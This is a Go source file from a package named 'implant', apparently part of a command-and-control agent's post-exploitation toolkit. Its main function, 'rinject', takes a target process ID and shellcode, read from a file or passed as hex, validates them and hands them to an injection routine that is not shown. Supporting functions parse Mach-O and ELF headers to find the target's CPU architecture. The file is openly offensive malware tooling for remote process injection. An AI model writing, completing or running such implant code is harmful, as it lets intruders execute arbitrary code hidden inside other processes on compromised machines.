package implant

import (
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"os"
	"runtime"
	"strconv"
	"strings"
)


const rinjectMaxShellcodeBytes = 1 << 20









func rinjectCommand(a *agent, args []string) (string, error) {
	if a == nil {
		return "", fmt.Errorf("rinject: agent state unavailable")
	}
	if len(args) != 2 {
		return "", fmt.Errorf("usage: rinject <pid> <file | hex:<bytes>>")
	}

	pid64, err := strconv.ParseInt(args[0], 10, 32)
	if err != nil || pid64 <= 0 {
		return "", fmt.Errorf("rinject: invalid pid %q", args[0])
	}
	pid := int(pid64)
	if pid == os.Getpid() {
		return "", fmt.Errorf("rinject: refusing to inject into the agent process itself (pid %d)", pid)
	}

	var sc []byte
	if h, ok := strings.CutPrefix(args[1], "hex:"); ok {
		sc, err = hex.DecodeString(h)
		if err != nil {
			return "", fmt.Errorf("rinject: hex literal: %w", err)
		}
	} else {
		sc, err = os.ReadFile(args[1])
		if err != nil {
			return "", fmt.Errorf("rinject: read shellcode: %w", err)
		}
	}
	if len(sc) == 0 {
		return "", fmt.Errorf("rinject: shellcode is empty")
	}
	if len(sc) > rinjectMaxShellcodeBytes {
		return "", fmt.Errorf("rinject: shellcode is %d bytes; cap is %d", len(sc), rinjectMaxShellcodeBytes)
	}

	return rinjectInject(pid, sc)
}




func targetArchOfPath(path string) string {
	hdr := make([]byte, 64)
	f, err := os.Open(path)
	if err != nil {
		return ""
	}
	defer f.Close()
	if _, err := io.ReadFull(f, hdr); err != nil {
		return ""
	}
	if runtime.GOOS == "darwin" {
		return machOArchOfHeader(hdr)
	}
	if runtime.GOOS == "linux" {
		return elfArchOfHeader(hdr)
	}
	return ""
}

func machOArchOfHeader(hdr []byte) string {
	if len(hdr) < 8 {
		return ""
	}
	switch {
	case hdr[0] == 0xcf && hdr[1] == 0xfa && hdr[2] == 0xed && hdr[3] == 0xfe:
		cpu := binary.LittleEndian.Uint32(hdr[4:8])
		return machOCPUString(cpu)
	case hdr[0] == 0xca && hdr[1] == 0xfe && hdr[2] == 0xba && (hdr[3] == 0xbe || hdr[3] == 0xbf):
		n := int(binary.BigEndian.Uint32(hdr[4:8]))
		stride := 20
		if hdr[3] == 0xbf {
			stride = 32
		}
		var found string
		for i := 0; i < n && 8+i*stride+8 <= len(hdr); i++ {
			cpu := binary.BigEndian.Uint32(hdr[8+i*stride:])
			if s := machOCPUString(cpu); s != "" {
				if found == "" {
					found = s
				}
				if s == runtime.GOARCH {
					return s
				}
			}
		}
		return found
	}
	return ""
}

func machOCPUString(cpu uint32) string {
	switch cpu {
	case 0x0100000c:
		return "arm64"
	case 0x01000007:
		return "amd64"
	}
	return ""
}

func elfArchOfHeader(hdr []byte) string {
	if len(hdr) < 20 || string(hdr[:4]) != "\x7fELF" || hdr[4] != 2 {
		return ""
	}
	switch binary.LittleEndian.Uint16(hdr[18:20]) {
	case 183:
		return "arm64"
	case 62:
		return "amd64"
	}
	return ""
}
